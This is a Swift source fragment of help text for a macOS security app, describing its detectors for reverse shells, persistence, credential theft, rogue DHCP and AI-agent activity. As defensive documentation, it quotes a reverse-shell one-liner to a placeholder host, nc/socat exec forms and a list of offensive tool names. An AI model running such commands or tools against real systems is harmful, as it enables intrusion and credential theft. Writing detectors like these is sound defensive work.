                • The same operation again and again below an AI agent (exec.agent_repeat, T1059; opt-in, off by default): notified with medium severity when the same kind of operation runs many times in a short time below an AI coding agent. Only ssh, sudo or doas, curl or wget to another host, reading a credential file and git push are counted, and the same operation means the same program and arguments with letter case, spaces and digits folded (`ssh web01` and `ssh web02` are one). It counts the same operation, not a failure: whether each run worked is not looked at. Turn it on with `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.AgentRepeat -bool true`; the count (3 to 1000, default 6) is `RoamSwitch.ExecRule.AgentRepeatCount` and the window in seconds (30 to 86400, default 600) is `RoamSwitch.ExecRule.AgentRepeatWindowSecs`. Then restart the app, or turn process execution recording off and on. Ordinary loops such as repeated test or build runs are not counted, but a deploy to several hosts or a wait loop on a remote job is the same operation by the numbers and does notify. Notify only; it never contains anything. When RoamSwitch then asks about “A detection setting was changed outside the app”, press “Use the change”; until you do, the earlier value stays in force.
                • A program that is not Apple's runs under the name or signing identifier of an Apple program (exec.name_masquerade, T1036): notified when the signing identifier starts with com.apple. but the program is neither an Apple platform binary nor signed by Apple's own team, or when a file named like a system process (launchd, WindowServer, ...) runs from outside the system's places (high when it is unsigned or ad-hoc signed, otherwise medium). It is not judged inside the system folders, /Applications, /usr/local or /opt/homebrew.
                • Repeats: a hit with the same rule, program and parent is not notified again for five minutes after the first one. It is still recorded, and goes into the incident timeline marked “(repeat of the same detection within 5 minutes; not notified)”. Up to 20 repeats of the same hit are kept in those five minutes.
                • Alerts: a notification (Pro) plus an entry in the incident timeline (source execRecorder, action “notify only”). An alert never triggers the air-gap or any other isolation by itself.
                • Storage: segmented JSON Lines under /Library/Application Support/RoamSwitch/exec_log (root-only: 0700/0600, because command lines can contain secrets; the app, viewer and MCP server read only through the privileged helper), 200 MB / 14 days by default (changeable; the last 72 hours are kept up to 4 times the size while the disk has more than 5% and 1 GB free), crash-safe rotation. Segments are hash-chained so deleted, edited or truncated segments are detected (“Verify chain”); this is tamper-evident, not tamper-proof. Environment variables are never recorded, but command-line arguments can contain secrets.
                • Load control: a bounded queue that drops the oldest lines when overloaded (counted and shown), exponential-backoff restarts, and turning it off stops eslogger completely.
                • The attack-tool names of exec.offensive_tool_inventory and exec.offensive_tool_burst now include chisel, ligolo, ligolo-ng, suo5, stowaway, iox, venom, mimikatz, certipy, rubeus, kerbrute, bloodhound, sharphound, sliver, havoc, godzilla, behinder, antsword, weevely, fscan, gogo, ehole, oneforall, ksubdomain, dnsx, subzy, tlsx, cdncheck and the impacket tools. frp, nps, ngrok and ssh are left out because people use them every day. exec.offensive_tool_burst now also covers programs whose executable sits under /Users, /tmp, /private/tmp, /var/folders and similar places (agents written in Go or Rust that run the tools themselves). A program started from a terminal, ssh or login is still left out.
                • Viewer and export: menu → Malware Protection → “Process Execution Log…” (search, process tree, export to JSON Lines). MCP tools `search_exec_events` and `get_process_tree` (Pro, read-only). Output safety: process paths, arguments and signing IDs are attacker-controlled, so the tools strip control characters, cap each string at 300 characters, mask well-known secret formats and secret-named flag values as ****, and append a second text block (after the JSON) marking them as untrusted external data. The `query` text is matched against the already-masked command line only (a masked value can never be found by searching), must be at least 3 characters, and text queries are rate-limited per session, so the search cannot be used to probe for a secret character by character. The app's own viewer searches your own log in full.
                """,
                recommendation: "Turn it on if you want an execution history for incident triage, and allow RoamSwitch in Full Disk Access first. Treat alerts as leads to check in the log, not as proof of compromise."
            ),
            LocalizedEntry(
                id: "feat_persistence_monitor_guard",
                title: "Watch for New Auto-Launch Registrations (LaunchAgent / LaunchDaemon) (Pro)",
                summary: "Watches for new LaunchAgent / LaunchDaemon registrations in real time and notifies you when one launches a shell or script interpreter directly, or registers an executable with an invalid signature. It also notifies you when a suspicious line appears in a place that runs on its own, such as a shell start-up file.",
                details: """
                • Watched: `~/Library/LaunchAgents`, `/Library/LaunchAgents`, and `/Library/LaunchDaemons` via FSEvents (about 1.5-second debounce).
                • Judgment: recent infostealers persist by having validly Apple-signed `/bin/bash` or `/usr/bin/osascript` run a Base64-hidden script. Because the interpreter's own signature is valid, any registration that launches a bare interpreter is treated as suspicious regardless of signature, and its script arguments are also run through the static signature check. Unsigned or invalidly signed executables are flagged too. Homebrew services wrappers are exempt.
                • Detection only: without an EndpointSecurity entitlement, writing the plist can't be prevented. It is judged and reported within about 1.5 seconds of being written.
                • Also watched (places that run on their own): shell start-up files (`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.zlogout`, `~/.bashrc`, `~/.bash_profile`, `~/.bash_login`, `~/.profile`, `~/.bash_logout`, `~/.config/fish/config.fish`, `~/.config/fish/conf.d/*.fish`, `/etc/zshrc`, `/etc/zshenv`, `/etc/zprofile`, `/etc/zlogin`, `/etc/profile`, `/etc/bashrc`), `~/.ssh/rc` and `/etc/ssh/sshrc`, periodic scripts (`/etc/periodic/{daily,weekly,monthly}`, `/usr/local/etc/periodic/*`, `/etc/{daily,weekly,monthly}.local`; only where they exist), the folders where git hooks are kept (`~/.git-templates/hooks`, `~/.config/git/hooks`, the `.git/hooks` of working copies up to four levels below the home folder (at most 400) and the folder `core.hooksPath` names; only executable hooks, never `*.sample`; nothing inside Desktop, Documents, Downloads or Library is searched, except project folders you registered; a submodule or linked worktree, whose `.git` is a file, is followed to its real git directory (`.git/modules/<name>/hooks`, or the main repository's `.git/hooks` that a linked worktree shares), and a shared folder is watched once; working copies beyond the 400th are not watched, and then `get_guard_status` shows persistenceMonitor as partial with `scopeLimited` true in its readers), login/logout hooks (LoginHook / LogoutHook in `/Library/Preferences/com.apple.loginwindow.plist`) and Folder Action scripts (`~/Library/Scripts/Folder Action Scripts` and `/Library/Scripts/Folder Action Scripts`; compiled AppleScript is read with osadecompile, `.scptd` bundles are not read). Checked every 5 seconds; the first pass only records what is already there and notifies nothing. `emond` is not covered.
                • Python start-up files: the files Python runs by itself every time it starts are watched too. These are the `.pth` files, `sitecustomize.py` and `usercustomize.py` in Python's own site folders and in virtual environments under the home folder (searched four folders down and again every minute; Desktop, Documents, Downloads and Library are skipped), and the module a `.pth` file imports from its own folder. Only code that reads three or more kinds of credential store, decodes data and runs it directly, downloads content and runs it directly, or has the shape of a reverse shell is reported; a module that hides its strings is not seen.
                • Judgment (the places above): only a line shaped like a reverse shell, decode-and-run, download-and-run, or a program run from a temporary folder (`/tmp`, `/var/folders` and so on) is reported. An ordinary new line is not. Shell start-up files, `~/.ssh/rc` and git hooks are edited by their owner all the time, so a suspicious line that was already there is not reported again, only one that is new. A login/logout hook is reported just for being set.
                • Default: on by default with Pro. Toggle under Malware Protection → "Watch for New Auto-Launch Registrations (LaunchAgent/Daemon) (Pro)".
                """,
                recommendation: "If you get an unfamiliar registration alert, inspect the plist shown in the notification and delete it if you don't recognize it. Right after installing a legitimate app, it's usually fine. For an alert about a start-up file or similar, check the line shown in the notification and delete it if you don't recognize it."
            ),
            LocalizedEntry(
                id: "feat_web_worker_crash_guard",
                title: "Watch for Web Server Workers Crashing (Pro)",
                summary: "Notifies you when nginx, Apache or PHP-FPM workers crash repeatedly in a short time. The master process replaces each worker, so no other check sees it.",
                details: """
                • Watched: the error logs of nginx, Apache and PHP-FPM (Homebrew and the macOS built-in one) and any `error_log` named in the nginx or PHP-FPM configuration. Every 5 seconds only the lines added since the last read are read.
                • Judgment: three exits in five minutes by a crash signal (SIGSEGV, SIGABRT, SIGBUS, SIGILL, SIGFPE). SIGKILL and the like are not counted.
                • Notification only: once per server per hour; nothing is stopped or blocked.
                • Default: on with Pro.
                • State: there is no switch; it starts with the app. The number of logs followed is shown in the "Web shell detection rule settings…" window of the menu. With no log to follow (a Mac that runs no web server, for example) nothing is watched, and webWorkerCrashWatch in `get_guard_status` is off (reason log_not_found). The notification is Pro only.
                • Log rotation: when a log is replaced by another file, gets shorter, or is emptied in place and written again (copytruncate), the new content is read from the top. Even when it has grown past the old position again after a copytruncate, a hash of its first 256 bytes tells it apart.
                """,
                recommendation: "Check the error log with `grep signal`, then look in the access log at the same times for the requests just before each crash. Also check whether nginx or Apache is missing a security fix."
            ),
            LocalizedEntry(
                id: "feat_docker_event_guard",
                title: "Detect Docker Privileged Containers & docker.sock Mounts (Pro, Off by Default)",
                summary: "Notifies you, at container start, about risky Docker settings that can lead to container escape, such as containers started with `--privileged` or with `/var/run/docker.sock` mounted.",
                details: """
                • How: every 20 seconds `docker ps` finds only newly started containers, and `docker inspect` checks their settings. The detection format is identical to the Linux edition's, so both platforms flag the same conditions.
                • Notification only: it's a risky configuration, not a confirmed compromise (a monitoring agent may be run privileged on purpose), so nothing is blocked automatically.
                • Off by default: most users don't use Docker, so it's off even with Pro.
                • Test: "⚠️ Docker Risk Detection Simulation (Test Mode)…" checks the notification path without touching Docker.
                • Exegol (pentest environment) containers: when a container flagged for privileged mode or similar carries `org.exegol.*` labels or uses an official Exegol image (`registry.exegol.com/exegol`, `nwodtuhs/exegol`), the notification gets one more line saying so. Being an Exegol container is never a reason to notify by itself (many people start them on purpose).
                • What it does not see: containers already running when you switch it on are not inspected. It checks every 20 seconds, so a container that starts and ends in between is not seen. While docker does not answer (Docker Desktop stopped, or not installed) nothing can be detected, and the menu item gets ⚠️ and the reason.
                """,
                recommendation: "If you use Docker for development, enable it to spot container-escape risks early."
            ),
            LocalizedEntry(
                id: "feat_reverse_shell_watch",
                title: "Live Reverse-Shell Detection (Pro)",
                summary: "Every few seconds, checks whether the input and output of a shell or interpreter run by the logged-in user are an outward TCP connection to an external server, and notifies you of a suspected reverse shell. Pro only, on by default.",
                details: """
                • How to open: toggle via the menu bar item "🐚/✅ Watch for reverse shells (Pro)".
                • How it works: every 4 seconds it reads the process list and each process's open file descriptors with libproc. No external command such as lsof is run, and the contents of the connection are never read. When RoamSwitch's network extension is installed, the process that owns an outbound TCP connection is also checked right away, as soon as the extension sees the connection. The check every 4 seconds runs as before, with or without the extension.
                • What it detects: (1) a shell or interpreter (sh, bash, zsh, python, perl, ruby, php, node and similar) whose input (fd 0) and output (fd 1) are the same established outward TCP connection (`bash -i >& /dev/tcp/H/P 0>&1`, or a Python one-liner that dup2s a socket). (2) nc, ncat or socat running a program on the connection with `-e`, `--exec` or `exec:`. (3) an nc beside a shell, started by the same parent, whose input and output are pipes (the `mkfifo` loop; the nc that ships with the Mac has no `-e`, so this is the form used there).
                • Which peers: public addresses by default. The home LAN, Tailscale (100.64.0.0/10) and containers are not watched, so remote development and ProxyCommand do not raise false alarms. The menu item "Reverse-shell watch: include peers on the local network" (or `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ReverseShellWatch.IncludePrivateV1 -bool true`) adds them; loopback is never watched.
                • What counts as outward: a connection accepted on a listening port, or one whose local port is below 49152, is not treated as a reverse shell.
                • When it notifies: only when the same state is seen in two scans in a row, once per process. The same program name connecting to the same peer is notified at most once every 15 minutes.
                • Notify only: it never ends the process or cuts the network by itself.
                • Limits: the app reads the logged-in user's own processes, and the root helper reads those of other accounts, root's included (a helper older than the app is not asked, and a root-owned process is then not seen). Programs with a name outside the list are not watched, and neither are connections to private addresses unless that menu item is on. A reverse shell that is only written in a script file is not seen until it connects.
                • Allow list: for a program you recognise, use the menu item "Add the latest reverse-shell detection to the allow list…" to add it as "name@destination".
                • The process-exec recorder (feat_exec_recorder) rule `exec.reverse_shell_argv` detects the shape spelled out on a command line when the process starts. This feature detects the actual state after it has connected.
                • Automatically disabled if the Pro license is lost.
                """,
                recommendation: "When it notifies, check the program's path and its parent process. If you do not recognise it, end the process and disconnect from the network before investigating."
            ),
            LocalizedEntry(
                id: "feat_network_settings_watch",
                title: "Network Settings Change Monitoring (Rogue DHCP & WPAD, Pro)",
                summary: "Compares the DNS servers, router and proxy auto-config (PAC) that the connected network handed out with what the same network gave before, and notifies you of a difference. It is a clue to a rogue DHCP server or a WPAD man-in-the-middle attack. Pro only, on by default.",
                details: """
                • How to open: toggle via the menu bar item "🌐/✅ Watch for network settings changes (Pro)".
                • How it works: it receives changes from the macOS system configuration store (SCDynamicStore), waits a few seconds, then reads the DNS and router of the wired and Wi-Fi (en) interfaces. No external command and no network traffic is used.
                • What it compares with: a network is told apart by its Wi-Fi name (SSID), or by the router's hardware address when the name cannot be read and on wired links. A network seen for the first time is only learned, with no notification.
                • Changes it reports: (1) a DNS server never seen on that network (the router's own address, well-known public resolvers and RoamSwitch's secure DNS are excluded). (2) a router never seen and a DNS server never seen appearing together, which is what a rogue DHCP server hands out; the notice advises you to stop using the network if you do not recognize the change. (3) a proxy auto-config (PAC) from a host never seen. (4) "Auto Proxy Discovery" (WPAD) newly turned on. If the router itself is new and also hands out its own address as a DNS server, you get the same notice (new router plus new DNS server); the router's own address is excluded only when the router is already known.
                • What it ignores: a router that changes alone is only remembered (a replacement is common, and gateway changes are covered by the network history and the ARP monitor). VPNs, Tailscale and other tunnels (utun and so on) are not read. DNS saved in a service's settings (by you, a configuration profile or RoamSwitch's secure DNS) did not come from the network, so it is not compared with the network's history (the point below covers it). A DNS-over-HTTPS profile does not appear here. On a network that has shown three or more routers (a campus or office with a subnet per location), a new router is treated as ordinary.
                • Saved DNS: a DNS server that is new to the saved settings of a wired or Wi-Fi service (written by `networksetup -setdnsservers` or by the Network pane in System Settings) is reported once, as a weak notice. The router's own address, loopback, well-known public resolvers, RoamSwitch's secure DNS and anything that service had saved before are excluded. Who wrote the saved setting cannot be told, so a change you made yourself looks the same; accept it from the menu to record it as known. The first look after the watch starts, and a service seen for the first time, are only learned. Services of tunnels (utun and so on) are not read.
                • Accepting: the same notice is sent only once. For a change you know the reason for, such as replacing the router, choose "Update the network settings baseline to the current state…" in the menu to record the present state as that network's own. It never accepts by itself.
                • Relation to the audit: the audit item "Proxy auto-discovery (WPAD / PAC)" (proxy_autodiscovery) checks whether WPAD or a network-supplied PAC is in force right now.
                • Notify only: it changes no setting and blocks nothing.
                • Limits: a rogue DHCP server itself cannot be seen; only the difference in its result is a clue. A rogue server that hands out the same DNS and router as before is not found. macOS has no LLMNR. The NetBIOS name service (netbiosd) does exist on macOS, but tampering with its replies is not monitored. mDNS (Bonjour) is a feature that works as designed and is not treated as a finding.
                • Automatically disabled if the Pro license is lost.
                """,
                recommendation: "When it notifies, check the network name and the DNS servers or router shown. If you changed the router or provider, accept it; if you do not recognise it, stop using that network."
            ),
            LocalizedEntry(
                id: "feat_browser_credential_watch",
                title: "Browser Credential Access Monitoring (Pro, Off by Default)",
                summary: "Notifies you when a program other than the browser reads the file in which a browser keeps its saved passwords or cookies. Pro only, off by default, notify only. Programs you recognise, such as a backup program, can be excepted.",
                details: """
                • How to open: menu item "Browser Credential Access Monitoring (Pro)". It is off by default, even with Pro. It learns who opened the file from the Endpoint Security extension; without the extension it falls back to watching the files itself and looking up the program with lsof afterwards, which can fail to name the program.
                • What it watches: the saved-password and cookie files of Chrome, Brave, Edge, Vivaldi, Chromium, Arc, Opera and Opera GX (Login Data, Cookies), of Firefox (logins.json, key4.db, cookies.sqlite), and Safari's Cookies.binarycookies only where macOS lets RoamSwitch read that folder. A read by the browser itself is not reported.
                • The notice: names the store, the program (full path and PID), its parent and its command. A read by a program you do not know can be credential-stealing malware (MITRE T1539). Notify only: it never cuts the network.
                • Exceptions (Pro): a backup program such as rsync, restic or Carbon Copy Cloner reads these files by design. Use the button on the notice, or type an entry in the menu item "Stopped browser credential notices…". An entry is a signing Team ID (every program of that developer; the signature must be valid) or a program path (that exact path; a different file put at the same path later still matches, because a path carries no signature). An entry has no expiry; the list holds up to 64 entries, and the buttons on notices can be used 20 times a day. "Resume all stopped notices" in the window clears the list.
                • No button for general-purpose tools: a notice about a shell, an interpreter or a network tool such as sh, python or curl has no button, because excepting it would hide every script run through it. Such an entry can only be added by typing it in the window.
                • What an excepted access does: no banner and no notification entry. It is recorded in the security activity log as information ("excepted by the person"; `get_incident_timeline`, source browserCredentialWatch), and it does not appear in `recentEvents` of `get_browser_credential_watch_status`. The watch stays on and counts as active.
                • MCP: the `browserCredentialWatchGuard` entry of `get_guard_status` has `userExclusionCount` and `userExclusions` (kind, value, developerName, addedAt, source), read only. Nothing can be excepted through MCP. `source` says how the entry was added (a button of the notice, or typed); entries saved by an earlier version have none.
                """,
                recommendation: "If you did not set the program up yourself, treat the notice as real: find where the program came from, end it, and change the passwords saved in that browser. Except only programs you installed on purpose, such as a backup tool."
            ),
        ]
    }

    // MARK: - Features: audit, monitoring & platform

    private static func featuresEnAudit() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_critical_path_fim",
                title: "Critical System File Tampering Monitor (Critical Path FIM) (Pro)",
                summary: "Records a SHA-256 baseline of critical files such as sudoers, SSH configuration, PAM, and hosts, which legitimate OS updates and app installs almost never change, and notifies you of any modification, deletion, or new file.",
                details: """
                • Files: `/etc/sudoers`, everything under `/etc/sudoers.d/`, everything under `/etc/pam.d/`, `/etc/ssh/sshd_config`, everything under `/etc/ssh/sshd_config.d/`, `/etc/hosts`, and root's `~/.ssh/authorized_keys`. They are root-only, so the privileged helper computes the hashes.
                • When: FSEvents on `/etc`, `/etc/pam.d`, and `/etc/ssh` trigger a near-real-time rescan, with an hourly scan as a backstop.
                • Baseline: captured on the first scan. A detected change or deletion is never adopted as the new baseline automatically, so the finding persists until a human reviews it; the same state isn't re-notified, and any further change alerts again. A new or deleted file under `/etc/ssh/sshd_config.d/` is notified once and then reflected in the baseline. sudoers, sudoers.d, PAM (`/etc/pam.d/`) and root's authorized_keys are protected detections: nothing there is taken in automatically, new and deleted files included, and neither the repeat-notification gate nor a maintenance window holds their alerts back (feat_automation_safety). `/etc/pam.d/sudo_local`, created when Touch ID for sudo is turned on, is notified once and stays a finding until it is accepted. When a PAM file changes after a macOS update, the alert says so. To accept them, use Malware Protection → "Accept Current State of Critical Files…", which lists the differences first.
                • Blind-spot warning: if the helper can't be reached for 3 scans in a row, you're told that tamper detection isn't working.
                • Note: while Link Guard runs in its hosts fallback, RoamSwitch itself may rewrite its managed section of `/etc/hosts`. LaunchAgents / Daemons are covered by feat_persistence_monitor_guard.
                • Default: turned on automatically the first time Pro is activated. Menu: Malware Protection → "Periodically monitor critical system files for tampering (Pro)".
                • SSH clue: the notification adds the SSH sessions logged in during the same period (from 30 minutes before the change): source, account, authentication method and whether the session is still open. It is only a clue from overlapping times and cannot tell whether that session changed the file (this Mac does not record which process wrote to it). If no SSH login was found, it says so.
                """,
                recommendation: "When alerted, check whether you made the change yourself (e.g. `sudo visudo` or a config edit). If not, inspect the file immediately and consider changing your password."
            ),
            LocalizedEntry(
                id: "feat_security_log_audit",
                title: "Mac Security Log Audit (Manual, Template Anomaly Detection, AI Consultation Copy)",
                summary: "Extracts sudo failures, SSH connections, Gatekeeper blocks, XProtect detections, and authentication events from macOS Unified Logging, and also lists new log patterns and frequency spikes (template anomalies). Available in the free edition.",
                details: """
                • Open: Mac Security Audit → "📜 Mac Security Log Audit…", or the MCP tool `audit_security_logs`.
                • Period: past 24 hours, 3 days, or 7 days.
                • Summary cards: Sudo failures, SSH connections, Gatekeeper blocks, XProtect detections, template anomalies. Filter by category and search.
                • Template anomalies: log lines are turned into patterns by masking variable parts (IP addresses, hex addresses, numbers). It surfaces patterns never seen on this Mac ([new]) and spikes far above their usual frequency ([spike z=…], z-score 3 or more). Each pattern's frequency is learned after 3 observations, after which normal volume no longer alerts.
                • Plain-language verdict: an on-device rule-based assistant summarizes the result for non-experts with specific things to check (no external API).
                • Output: "Copy Report", "Copy Materials for AI Consultation" (copies a question plus logs to paste into Claude, ChatGPT, and similar; RoamSwitch sends nothing), and "Export CSV (Pro)".
                """,
                recommendation: "Run it when suspicious notifications keep coming or the Mac behaves oddly, and check for XProtect detections or a surge in sudo failures."
            ),
            LocalizedEntry(
                id: "feat_scheduled_log_audit",
                title: "Scheduled Log Audit (Pro)",
                summary: "Runs the log audit in the background every hour. It notifies you only about log lines whose kind and next step are clear, such as authentication failures and permission changes. Statistical anomalies whose kind cannot be determined are not notified; they are recorded in notification history.",
                details: """
                • Schedule: every hour, analyzing the last hour. The first scan runs about 10 seconds after enabling, but because it includes the app's own startup logs, that run only learns and never notifies.
                • Kinds that notify: refused sudo attempts (a wrong password and the like), SSH login failures and successes, failed administrator authentication, privacy permission resets, Gatekeeper blocks, kernel warnings (panic, watchdog), disk and file system errors, and repeated app crashes (the same app 3 or more times in one analysis). The severity is fixed per kind and does not depend on how large a statistic is.
                • Notification: the conclusion, what to do, and the cause, then the program and its signature, when it first appeared, how often this kind occurred before, and the `log show` command that shows the lines.
                • Recorded in notification history only: runs with administrator rights (such as a successful administrator authentication). New patterns and frequency spikes whose kind cannot be determined are recorded as one item, "Log audit: unclassified new patterns: N", with no notification.
                • Shared with manual audit: uses the same analysis and learned baseline as the manual Mac Security Log Audit and the MCP tool `audit_security_logs`. While the scheduled log audit is running (switched on, with Pro active), an audit through MCP only examines and answers: it changes neither the learned baseline nor the notification history, so the next scheduled audit still notifies you about what MCP found first.
                • Default: turned on automatically the first time Pro is activated. Menu: Malware Protection → "Scheduled Log Audit (Pro)".
                """,
                recommendation: "When a notice arrives, paste the command on its Check line into Terminal to see the log lines. If it was your own action (your own sudo, your own failed login), nothing needs to be done."
            ),
            LocalizedEntry(
                id: "feat_containment_incident_timeline",
                title: "Containment Incident Timeline (Unified Record, MITRE ATT&CK Mapping)",
                summary: "Stores the four automatic responses (ARP spoofing, ransomware bait files, XProtect-linked cutoff, unknown-port auto-block) in one chronological record on the device, so you can later review what happened, what was done, and when it was resolved.",
                details: """
                • Recorded: time, source, severity, summary, process name and PID (when known), action taken, and resolution time and reason (released manually, auto-released on timeout, or allowlisted).
                • MITRE ATT&CK: a technique ID is attached only when the mapping is certain (ARP spoofing = T1557; bait file deleted or renamed = T1485; encryption = T1486; other tampering = T1565). Nothing is guessed.
                • Storage: `~/Library/Application Support/RoamSwitch/containment_incident_timeline.json` (latest 200). Never sent anywhere.
                • The MCP tool `get_incident_timeline` returns this unified timeline (useful for triage with a local AI during an Air-Gap). Per-guard history is also available via `get_canary_status`, `get_port_anomaly_incidents`, and `get_runtime_threat_status`.
                • When an evidence bundle is saved, the saving is added as a record under the detection record, and the detection record gets the bundle name and the SHA-256 of its manifest. A link is made only when the id of the triggering record is known, never because two records are close in time. `get_incident_timeline` adds parentEventID, rootEventID and evidenceRefs only where they exist. `get_incident_timeline` also checks each bundle named by evidenceRefs against the anchor chain as it is now and returns the result in evidenceChecks (matches, bundle_missing, manifest_altered, ref_changed, chain_broken, not_anchored, unchecked), with stale set to true when the reference no longer matches.
                • When the record file cannot be read (damaged, or no permission), it is reported as unreadable instead of an empty list (the activity log window, and recordFile is unreadable in `get_incident_timeline`). A damaged file is set aside as .bak before the next record is written (it is neither overwritten nor deleted).
                • Record chain: each record carries the hash of the record before it (prevHash, SHA-256). When part of the record was edited or removed and the chain does not check out, the activity log window shows a banner, and `get_incident_timeline` reports it in chain and chainBreak. It is a warning only: every record that could be read is still shown. There is no key, so a rewrite of the whole file is not told apart.
                • Lost input: when the input of the guard that made a record was lost from 5 minutes before to 1 minute after it (or is lost now), the record gets blindNear, and the activity log says related events may have gone unseen.
                • Grouping: besides processes linked to the same cause through what started what, and the same process, the incidents of `get_incident_timeline` also group records about the same remote address (the SSH source, a port scan's source, a reverse shell's peer; within 60 minutes) and records from the same SSH session (sshSession). The grouping is an automatic estimate, not proof of one attack.
                """,
                recommendation: "After an automatic cutoff, review this timeline together with the notification history to find the cause and prevent a recurrence."
            ),
            LocalizedEntry(
                id: "feat_automation_safety",
                title: "Protected Detections, Maintenance Window, and the Record and Limits of Automatic Responses",
                summary: "The detections that always need a person (protected detections) are decided in one place, and their alerts are never held back. Every automatic block, pause and isolation is recorded and confirmed against the real state, and anything beyond the set range of automatic responses becomes a recommendation only.",
                details: """
                • Protected detections: a read of a decoy credential (honeytoken), and changes to sudoers and sudoers.d, PAM (`/etc/pam.d/`) and root's authorized_keys. They are exempt from the repeat-notification gate, from a maintenance window and from any automatic adoption into a baseline. A PAM change after a macOS update is not taken in automatically either; the alert says it was found after the update. Only "Accept Current State of Critical Files…" takes them into the baseline.
                • Maintenance window: menu → "Recovery and uninstall" → "Start a maintenance window…". Choose 1, 2 or 4 hours; a reason is required. An administrator's password is needed, and the privileged helper stores it with root rights. During it, notifications other than protected detections are kept in the notification history without a banner or sound, and one summary is shown when it ends. Detection and automatic responses keep running.
                • Record of automatic responses: blocking an SSH source, blocking a port-scan source, the Air-Gap, pausing a process and locking a web server account are recorded by the privileged helper before and after they run (`/Library/Application Support/RoamSwitch/action_journal.jsonl`, readable and writable by root only). After each one, the pf rules (`pfctl -sr`) or the process status are read back, and it is marked done only when it is in effect. If the helper restarted midway, the record is settled from the real state at start. Quarantined files are recorded by the app in its own record.
                • Emergency network recovery: first, the recorded network responses (Air-Gap, SSH source blocks, port-scan source blocks) are undone newest first; then the usual items are reset. Paused processes and locked accounts are released from their own screens.
                • Limits for automatic responses: menu → "Recovery and uninstall" → "Limits for automatic responses…". Set how far automatic responses may go (nothing / up to blocking a source / up to pausing a process / up to the Air-Gap). Anything beyond is not done, and "An automatic response became a recommendation" is notified (once an hour per kind). Responses you make by hand are not limited. Changing them needs an administrator's password.
                • None of this can be changed from an AI agent (MCP).
                """,
                recommendation: "When you know that work or an update will cause many notifications, use a maintenance window, then check the summary and the notification history."
            ),
            LocalizedEntry(
                id: "feat_forensic_evidence_bundles",
                title: "Incident evidence bundles and tamper detection",
                summary: "Evidence bundles that are saved automatically when ransomware or a runtime threat is contained are checked later, against a chain record kept outside the bundles, to see whether they were altered. It detects tampering; it does not prevent it.",
                details: """
                • Saving: when ransomware or a runtime threat is contained, the process list, the network connections, recently modified files in the watched folders and (if one is identified) the suspected process's open files are saved as a bundle under `~/Library/Application Support/RoamSwitch/incident-evidence/`. manifest.json holds the SHA-256 of each file. A packet capture and process memory are not included. The addresses, ports and states of the suspected process's TCP and UDP sockets are saved too (`process/network.json`; not what was sent over them). Exception: if you switch on the optional "Packet pre-roll" (off by default, Pro), the traffic of the last seconds is saved with each packet cut at the end of its headers (no content; `packet_preroll/`, with the SHA-256 of each file). The capture itself writes the first 96 bytes of each packet (the headers and, when they are short, a little of the content) to a folder only root can read, for the last short while only.
                • Link: manifest.json holds the id of the detection record that started the capture (only when it is known). In the incident timeline the detection record points to this bundle by name.
                • Chain: the SHA-256 of the bundle's manifest is written, one line at a time and together with the hash of the previous line, to `chain.log` outside the bundle (in the same incident-evidence folder, 0600). A write is committed only after it has been flushed to disk (F_FULLFSYNC).
                • Checking: the read-only MCP tool `get_forensic_evidence_bundles` returns an `integrity` value for each bundle: `verified`, `manifest_altered`, `artifact_altered:<name>`, `artifact_missing:<name>`, `not_anchored` (a bundle captured before the chain existed, or whose line was removed) or `chain_broken` (the chain is broken and its readable part has no line for this bundle, so it cannot be checked). It also returns `chainOk` and `chainBrokenAt` for the whole chain, and `missingBundles` for bundles the chain lists that are gone.
                • Start mark and chain head: a new log begins with a start mark (a line for the bundle `@genesis`). In a log that has one, a bundle captured after the mark but with no line is `anchor_removed` (its line was cut off the end); a bundle from before the mark stays `not_anchored`. `get_forensic_evidence_bundles` and `get_incident_timeline` also return `chainHead` (`seq` is the number of lines, `chain` the hash of the last one). Keep it outside this Mac and pass it back later as `witness` (`SEQ:HASH`): `chainWitness` is then `consistent`, `truncated` (fewer lines than before), `diverged` (that line's hash differs), `invalid` or `chain_broken`. The head of each new line is also written to the system log (tag `roamswitch-evidence`). Each manifest records how long the capture took (`durationMs`) and when each artifact was done (`elapsedMs`).
                • When the chain stops following on: no line is added to that log, so the place where it broke is not hidden. It is kept under a name that begins with `chain-broken-`, a new log is started, and you are notified once. The new log begins with the name and SHA-256 of the log that was kept. Logs that were kept are never deleted. The cause is either that the log was edited, or a bug in earlier versions, which could save two bundles at the same time. `get_forensic_evidence_bundles` and `get_incident_timeline` list the logs that were kept in `earlierBrokenLogs` (`chainOk` is about the log in use now only). A bundle saved after the point where a kept log broke shows as `chain_broken`. When too many logs have been kept, no new log is started: move them to another folder as the notification says.
                • Limit: this is tamper detection, not tamper prevention. Someone who can rewrite both the folder and the log can build a history that is consistent.
                """,
                recommendation: "Before you rely on a bundle whose `integrity` is not `verified`, check whether the folder was modified. `not_anchored` also appears for bundles captured before the chain existed."
            ),
            LocalizedEntry(
                id: "feat_security_activity_log",
                title: "Security Activity Log (Search, Filter, and a Time-Series Chart Across Every Incident)",
                summary: "Unifies the containment incident timeline and confirmed email-attachment malware detections into one screen you can search by keyword, filter by category/severity, and drill into via a time-series chart.",
                details: """
                • Open it: menu "Mac Security Audit" → "📈 Security Activity Log…".
                • Data sources: the containment incident timeline (feat_containment_incident_timeline, latest 200 entries) unioned with confirmed malware detections from webmail download protection (feat_webmail_download_guard).
                • Filters: category (ARP spoofing, ransomware bait file, XProtect-linked Air-Gap, port anomaly, ClickFix, exec recorder, ransomware entropy detection, honeytoken, browser credential watch, reverse shell watch, network settings watch, dangerous download), severity (all/info/warning/critical), time range (past 24 hours / past 3 days / past 7 days / all time), and free-text search (case-insensitive substring match across the summary, detail, and category name).
                • Time-series chart: a bar chart of detection counts across the selected range — hourly bars for a 72-hour window or less, daily bars beyond that, switched automatically. Click a bar to narrow the list to just that time window; click it again to clear the drill-down.
                • Display limit: shows up to the latest 500 entries (a message tells you when more exist and to narrow the filters).
                • Export: CSV export (Pro). In CSV exports (notification history, log audit, activity log, CVE scans and similar), a cell that starts with =, +, -, @, a tab or a carriage return gets a ' in front so that a spreadsheet does not run it as a formula (an npm @scope/pkg also gets the ').
                • How it differs from similar screens: "Mac Security Log Audit" covers a different data source — macOS's own Unified Logging (sudo, SSH, Gatekeeper, XProtect). "Notification History" is the 7-day record of every notification banner RoamSwitch sent. This screen is the one place to search across RoamSwitch's own containment decisions.
                """,
